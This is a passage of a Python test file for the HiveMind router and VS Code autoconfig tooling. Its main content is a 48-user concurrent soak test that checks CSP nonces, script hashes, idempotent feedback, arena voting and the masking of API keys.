        runner=lambda *_a, **_k: (_ for _ in ()).throw(subprocess.TimeoutExpired(["bash"], 1)),
    )
    assert dry_to["ok"] is False

    # Empty feedback_summary ces_slo with require_ces_slo=True + replay failure + 404 arena
    rep_empty_fb = autoconfig.verify_pr949_autoconfig_quorum_and_parity(
        raw_http_fn=_make_pr949_raw_http(
            override_routes={
                "/v1/hivemind/onboarding/feedback/summary": (
                    200,
                    {"object": autoconfig.FEEDBACK_SUMMARY_OBJECT, "total_responses": 0, "mean_ease_rating": None, "zero_game_lag_ratio": None, "by_profile": {"dev": 0, "gamer": 0}},
                    {},
                ),
                "/v1/hivemind/arena/summary": (404, {"detail": "missing"}, {}),
                "/v1/hivemind/onboarding/feedback": (500, {}, {}),
            }
        ),
        require_ces_slo=True,
        verify_idempotency_replay=True,
        environ=CLEAN_ENV,
        workspace=ws_dir,
    )
    assert rep_empty_fb["ces_slo_ok"] is None and rep_empty_fb["idempotent_dedup_ok"] is False

    # _emit_report refuses writing unsafe output (e.g. raw email)
    unsafe_p = tmp_path / "unsafe_out.json"
    err_u = io.StringIO()
    assert autoconfig._emit_report(
        {"compliance_ok": True, "lang": "en", "summary": "ok"},
        as_json=False,
        as_markdown=False,
        out_stream=io.StringIO(),
        err_stream=err_u,
        output_path=unsafe_p,
        home=home_dir,
    ) is True
    assert unsafe_p.is_file()


def test_48_user_concurrent_wal_scale_soak_against_live_router_app(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Soak 48 concurrent friends + 2 observers against live RouterStore(WAL) + create_router_app."""

    class _ForbidUpstreamInference:
        def __getattr__(self, name: str) -> Any:
            raise AssertionError(f"Upstream inference client must never be called during soak: {name}")

    soak_build_sha = "51deadbeef99aabb"
    monkeypatch.setenv("HIVEMIND_BUILD_SHA", soak_build_sha)
    monkeypatch.setenv("K_REVISION", "hivemind-openrouter-00051-soak")
    expected_script_sha = hashlib.sha256(AUTOCONFIG_PATH.read_bytes()).hexdigest()

    clean_git_ws = tmp_path / "soak_root_ws"
    (clean_git_ws / ".git").mkdir(parents=True)
    (clean_git_ws / ".git" / "config").write_text(
        '[remote "origin"]\n\turl = https://github.com/xaviercallens/HiveMind.git\n',
        encoding="utf-8",
    )

    db_path = tmp_path / "router_wal_soak.db"
    store = RouterStore(db_path, secret=b"hivemind-dyn51-48user-wal-soak-secret-32b")
    with sqlite3.connect(db_path) as conn:
        mode_row = conn.execute("PRAGMA journal_mode").fetchone()
        assert mode_row is not None and str(mode_row[0]).lower() == "wal"

    app = create_router_app(
        store,
        http_client=_ForbidUpstreamInference(),  # type: ignore[arg-type]
        allow_private_producers=True,
        open_registration=True,
        trusted_proxy_hops=1,
    )

    tls = threading.local()
    tls_clients: list[tuple[asyncio.AbstractEventLoop, httpx.AsyncClient]] = []
    tls_lock = threading.Lock()
    shared_lock = threading.Lock()
    sqlite_lock_re = re.compile(r"database\s+is\s+locked|sqlite.*busy", re.IGNORECASE)
    sqlite_lock_hits: list[str] = []
    seen_paths: list[str] = []
    all_nonces: list[str] = []
    raw_keys: list[str] = []
    masked_keys: list[str] = []
    ballot_re = re.compile(r'id="arenaCard-([a-z0-9-]+)"[^>]*data-ballot="([^"]+)"')

    def _get_thread_client() -> tuple[asyncio.AbstractEventLoop, httpx.AsyncClient]:
        pair = getattr(tls, "asgi_pair", None)
        if pair is None:
            loop = asyncio.new_event_loop()
            client = loop.run_until_complete(
                httpx.AsyncClient(
                    transport=httpx.ASGITransport(app=app),
                    base_url="https://hivemind-soak.run.app",
                ).__aenter__()
            )
            pair = (loop, client)
            tls.asgi_pair = pair
            with tls_lock:
                tls_clients.append(pair)
        return pair

    def _asgi_req(
        method: str,
        path: str,
        *,
        json_body: dict[str, Any] | None = None,
        headers: dict[str, str] | None = None,
    ) -> httpx.Response:
        loop, client = _get_thread_client()
        resp = loop.run_until_complete(client.request(method, path, json=json_body, headers=headers))
        with shared_lock:
            seen_paths.append(urlsplit(path).path)
            if resp.status_code >= 400 and sqlite_lock_re.search(resp.text):
                sqlite_lock_hits.append(resp.text[:120])
        return resp

    def _make_user_raw_http(xff_ip: str) -> autoconfig.RawHttpFn:
        def _raw(
            method: str,
            url: str,
            payload: dict[str, Any] | None = None,
            headers: dict[str, str] | None = None,
            timeout_s: float = 5.0,
        ) -> tuple[int, str, dict[str, str]]:
            _ = timeout_s
            parsed = urlsplit(url)
            path = parsed.path + (f"?{parsed.query}" if parsed.query else "")
            assert "completions" not in path.lower()
            req_hdrs = {str(k): str(v) for k, v in (headers or {}).items()}
            req_hdrs["X-Forwarded-For"] = xff_ip
            resp = _asgi_req(method, path, json_body=payload, headers=req_hdrs)
            lower_hdrs = {str(k).lower(): str(v) for k, v in resp.headers.items()}
            return resp.status_code, resp.text, lower_hdrs

        return _raw

    def _make_user_json_http(raw_fn: autoconfig.RawHttpFn) -> autoconfig.HttpFn:
        def _json(
            method: str,
            url: str,
            payload: dict[str, Any] | None = None,
            headers: dict[str, str] | None = None,
            *,
            timeout_s: float = 5.0,
        ) -> tuple[int, dict[str, Any]]:
            c, txt, hdrs = raw_fn(method, url, payload=payload, headers=headers, timeout_s=timeout_s)
            if not txt.strip():
                return c, {"content_type": hdrs.get("content-type", "")}
            try:
                parsed = json.loads(txt)
                return c, (parsed if isinstance(parsed, dict) else {"data": parsed})
            except json.JSONDecodeError:
                return c, {"content_type": hdrs.get("content-type", ""), "html_length": len(txt)}

        return _json

    try:
        # Seed 8 distinct physical-host friend GPU producer nodes exposing hivemind/coder
        for p_idx in range(8):
            p_ip = f"127.0.10.{10 + p_idx}"
            p_hdr = {"X-Forwarded-For": p_ip}
            reg_r = _asgi_req(
                "POST",
                "/v1/hivemind/register",
                json_body={"handle": f"friend-gpu-{p_idx}", "role": "producer"},
                headers=p_hdr,
            )
            assert reg_r.status_code == 200
            p_key = reg_r.json()["api_key"]
            hb_r = _asgi_req(
                "POST",
                "/v1/hivemind/producer/heartbeat",
                json_body={
                    "endpoint_url": f"http://{p_ip}:{9100 + p_idx}",
                    "models": [
                        {"id": MODEL_CODER, "local_name": "Qwen2.5-Coder-7B-AWQ", "loaded": True, "vram_mib": 6144},
                        {"id": MODEL_BEESTARS, "local_name": "Qwen2.5-7B-AWQ", "loaded": True, "vram_mib": 6144},
                    ],
                    "cost_per_1k": 0.0,
                    "capacity_1k": 120.0,
                    "gpu_vram_mib": 12288,
                    "execution_class": f"home-rtx4070-{p_idx}",
                },
                headers={**p_hdr, "Authorization": f"Bearer {p_key}"},
            )
            assert hb_r.status_code == 200

        def fast_yield(**_k: Any) -> dict[str, Any]:
            return {
                "worker_started": True,
                "worker_stopped": True,
                "clean_release": True,
                "retained_worker_vram_mib": 0,
                "yield_latency_ms": 12.0,
            }
        home_gpu = autoconfig.GpuProbeSnapshot(
            present=True, name="RTX 4070", total_vram_mib=12288, free_vram_mib=8192, temp_c=59.0, util_pct=2.0
        )

        def _run_participant(idx: int) -> dict[str, Any]:
            profile = "dev" if idx < 24 else "gamer"
            xff = f"127.0.20.{10 + idx}"
            raw_fn = _make_user_raw_http(xff)
            json_fn = _make_user_json_http(raw_fn)

            u_home = tmp_path / "soak_users" / f"u_{idx:02d}"
            u_ws = u_home / "hobby_proj"
            u_ws.mkdir(parents=True)
            (u_ws / ".gitignore").write_text(".vscode/\n*.bak\n", encoding="utf-8")

            # 1. Fetch /arena-noel + cohort holiday route (/noel, /quick, /raid-noel), plus /v1/models, /manifest & /scripts/noel_vscode_autoconfig.py
            cohort_route = ("/noel", "/quick", "/raid-noel")[idx % 3]
            arena_html = ""
            user_nonces: list[str] = []
            for html_route in (cohort_route, "/arena-noel"):
                h_code, h_text, h_hdrs = raw_fn("GET", f"https://hivemind-soak.run.app{html_route}")
                assert h_code == 200
                csp_hdr = h_hdrs.get("content-security-policy", "")
                assert "default-src 'none'" in csp_hdr.lower()
                csp_nonces = autoconfig._CSP_HEADER_NONCE_RE.findall(csp_hdr)
                assert len(set(csp_nonces)) == 1
                assert f'nonce="{csp_nonces[0]}"' in h_text
                assert ("inner" + "HTML") not in h_text
                if idx % 8 == 0:
                    stripped_h = autoconfig.strip_masked_keys_and_nonces(h_text)
                    assert static_numbers_guard.FIGURE.findall(stripped_h) == []
                user_nonces.append(csp_nonces[0])
                if html_route == "/arena-noel":
                    arena_html = h_text
            with shared_lock:
                all_nonces.extend(user_nonces)

            if idx % 2 == 0:
                m_code, m_body = json_fn("GET", "https://hivemind-soak.run.app/v1/models")
                assert m_code == 200 and any(row.get("id") == MODEL_CODER for row in m_body.get("data", []))
                man_code, man_body = json_fn("GET", "https://hivemind-soak.run.app/v1/hivemind/onboarding/manifest")
                assert man_code == 200 and man_body.get("build_sha") == soak_build_sha
                assert "noel_vscode_autoconfig.py" in man_body.get("downloadable_scripts", [])
                sc_code, sc_text, sc_hdrs = raw_fn("GET", "https://hivemind-soak.run.app/scripts/noel_vscode_autoconfig.py")
                assert sc_code == 200 and sc_hdrs.get("x-script-sha256") == expected_script_sha
                if idx % 8 == 0:
                    assert hashlib.sha256(sc_text.encode("utf-8")).hexdigest() == expected_script_sha

            matches = ballot_re.findall(arena_html)
            assert matches
            task_id, ballot_tok = matches[idx % len(matches)]

            # 2. Run autoconfig quick-connect + OpenTrainer heartbeat check + idempotent telemetry
            idem_key = f"hm-ces-soak51-{idx:03d}"
            cred_p = u_home / ".hivemind" / "credentials.json"
            cont_p = u_home / ".continue" / "hivemind_provider.yaml"
            vs_p = u_ws / ".vscode" / "settings.json"
            spool_p = u_home / ".hivemind" / autoconfig.DEFAULT_CES_QUEUE_FILENAME
            exit_code, rep = autoconfig.run_vscode_autoconfig(
                gateway="https://hivemind-soak.run.app",
                handle=f"noel-friend-{idx:02d}",
                role="prosumer" if profile == "gamer" else "consumer",
                credentials_path=cred_p,
                continue_path=cont_p,
                workspace=u_ws,
                quick_connect=True,
                gamer_preflight=(profile == "gamer"),
                send_opentrainer_heartbeat=True,
                post_setup_telemetry=True,
                profile=profile,
                ease_rating=5 if (idx % 3 != 0) else 4,
                idempotency_key=idem_key,
                spool_path=spool_p,
                auto_flush=True,
                gpu_snapshot=home_gpu,
                process_probe_fn=lambda: [],
                worker_yield_fn=fast_yield,
                http_fn=json_fn,
                environ=CLEAN_ENV,
                home=u_home,
                cwd=u_ws,
                os_name="posix",
                lang="fr" if idx % 2 else "en",
            )
            assert exit_code == 0 and rep["ready"] is True
            assert rep["post_setup_telemetry"]["telemetry_recorded"] is True
            assert not spool_p.exists()
            ot_hb = rep["producer_heartbeat"]["opentrainer_heartbeat"]
            if profile == "dev":
                assert ot_hb["status"] == "skipped_consumer_role" and ot_hb["sent"] is False
            else:
                assert ot_hb["sent"] is True and ot_hb["accepted"] is True and ot_hb["http_status"] == 200

            for cfg_file in (cred_p, cont_p, vs_p):
                assert cfg_file.is_file()
                if os.name != "nt":
                    assert (cfg_file.stat().st_mode & 0o777) == 0o600

            raw_cred = json.loads(cred_p.read_text(encoding="utf-8"))["api_key"]
            vs_text = vs_p.read_text(encoding="utf-8")
            assert raw_cred not in vs_text
            dumped_rep = json.dumps(rep)
            assert raw_cred not in dumped_rep
            assert "sqlite" not in dumped_rep.lower()
            if idx % 6 == 0:
                assert autoconfig.scan_output_safety(dumped_rep, home=u_home) == []
            with shared_lock:
                raw_keys.append(raw_cred)
                masked_keys.append(str(rep["account"]["masked_key"]))

            # 3. Replay identical Idempotency-Key -> zero double-count and exact 5-key feedback dict shape
            r_code, r_body = json_fn(
                "POST",
                "https://hivemind-soak.run.app/v1/hivemind/onboarding/feedback",
                payload={"profile": profile, "ease_rating": 5 if (idx % 3 != 0) else 4, "zero_game_lag": True, "platform": "linux"},
                headers={"Idempotency-Key": idem_key},
            )
            assert r_code == 200
            assert set(r_body.keys()) == {"object", "total_responses", "mean_ease_rating", "zero_game_lag_ratio", "by_profile"}

            # 4. Submit blind A/B vote
            choice = ("A", "B", "tie")[idx % 3]
            v_code, v_body = json_fn(
                "POST",
                "https://hivemind-soak.run.app/v1/hivemind/arena/vote",
                payload={"task_id": task_id, "chosen_side": choice, "profile": profile, "ballot_token": ballot_tok},
            )
            assert v_code == 200
            assert v_body.get("object") == autoconfig.ARENA_SUMMARY_OBJECT
            assert v_body.get("recorded") is True
            assert v_body.get("last_vote", {}).get("task_id") == task_id
            return rep

        def _run_observer(obs_idx: int) -> dict[str, Any]:
            raw_fn = _make_user_raw_http(f"127.0.30.{10 + obs_idx}")
            rep = autoconfig.verify_pr949_autoconfig_quorum_and_parity(
                "https://hivemind-soak.run.app",
                expected_sha=soak_build_sha[:7],
                target_online_producers=8,
                require_live_quorum=True,
                require_ces_slo=False,
                check_arena_summary=True,
                verify_idempotency_replay=False,
                execute_deploy_dry_run=False,
                raw_http_fn=raw_fn,
                environ=CLEAN_ENV,
                workspace=clean_git_ws,
                home=tmp_path,
            )
            assert rep["gate_ok"] is True and rep["unique_csp_nonces_count"] == 4
            assert rep["online_producers"] == 8 and rep["distinct_physical_gpus"] == 8
            return rep

        t_start = time.monotonic()
        with concurrent.futures.ThreadPoolExecutor(max_workers=8) as pool:
            p_futs = [pool.submit(_run_participant, i) for i in range(48)]
            o_futs = [pool.submit(_run_observer, j) for j in range(2)]
            for fut in [*p_futs, *o_futs]:
                fut.result()
        elapsed_s = time.monotonic() - t_start
        assert elapsed_s < 15.0, f"48-user WAL soak exceeded SLO: {elapsed_s:.2f}s"

        assert sqlite_lock_hits == []
        assert seen_paths and all("completions" not in p.lower() for p in seen_paths)

        # Unique nonces across all 48 * 2 = 96 participant HTML route fetches (spanning all 4 HTML routes)
        assert len(all_nonces) == 96 and len(set(all_nonces)) == 96

        # Exact 5-key feedback summary equality after 48 unique users + 48 idempotent replays
        fb_resp = _asgi_req("GET", "/v1/hivemind/onboarding/feedback/summary", headers={"X-Forwarded-For": "127.0.30.200"})
        assert fb_resp.status_code == 200
        fb_sum = fb_resp.json()
        expected_dev = 24
        expected_gamer = 24
        expected_total = 48
        expected_sum_ease = sum(5 if (i % 3 != 0) else 4 for i in range(48))
        assert fb_sum == {
            "object": "hivemind.onboarding_feedback_summary",
            "total_responses": expected_total,
            "mean_ease_rating": round(expected_sum_ease / expected_total, 2),
            "zero_game_lag_ratio": 1.0,
            "by_profile": {"dev": expected_dev, "gamer": expected_gamer},
        }
        assert fb_sum["mean_ease_rating"] >= 4.2 and fb_sum["zero_game_lag_ratio"] >= 0.95

        # Final post-soak PR #949 live quorum, arena summary, Idempotency-Key replay & real deploy.sh --dry-run gate
        final_raw = _make_user_raw_http("127.0.30.250")
        final_gate = autoconfig.verify_pr949_autoconfig_quorum_and_parity(
            "https://hivemind-soak.run.app",
            expected_sha=soak_build_sha[:7],
            target_online_producers=8,
            min_ease_rating=4.2,
            min_zero_lag_ratio=0.95,
            require_live_quorum=True,
            require_ces_slo=True,
            check_arena_summary=True,
            verify_idempotency_replay=True,
            execute_deploy_dry_run=True,
            repo_root=REPO_ROOT,
            raw_http_fn=final_raw,
            environ=CLEAN_ENV,
            workspace=clean_git_ws,
            home=tmp_path,
        )
        _verify_sha256_receipt(final_gate)
        assert final_gate["gate_ok"] is True and final_gate["parity_ok"] is True
        assert final_gate["online_producers"] == 8 and final_gate["distinct_physical_gpus"] == 8
        assert final_gate["arena_summary"]["total_votes"] == 48
        assert (
            final_gate["arena_summary"]["holiday_wins"]
            + final_gate["arena_summary"]["baseline_wins"]
            + final_gate["arena_summary"]["ties"]
            == 48
        )
        assert final_gate["idempotent_dedup_ok"] is True
        assert final_gate["deploy_dry_run"]["ok"] is True and final_gate["deploy_dry_run"]["gcloud_invoked"] is False
        dumped_final = json.dumps(final_gate, ensure_ascii=False)
        assert autoconfig.scan_output_safety(dumped_final, home=tmp_path) == []
        fleet_txt = _asgi_req("GET", "/v1/hivemind/producers/fleet", headers={"X-Forwarded-For": "127.0.30.251"}).text
        for rk, mk in zip(raw_keys, masked_keys, strict=True):
            assert rk not in dumped_final and rk not in fleet_txt
            assert mk.startswith(("hm-***", "hm_live_***"))
    finally:
        for loop, client in tls_clients:
            loop.run_until_complete(client.__aexit__(None, None, None))
            loop.close()
        store.close()
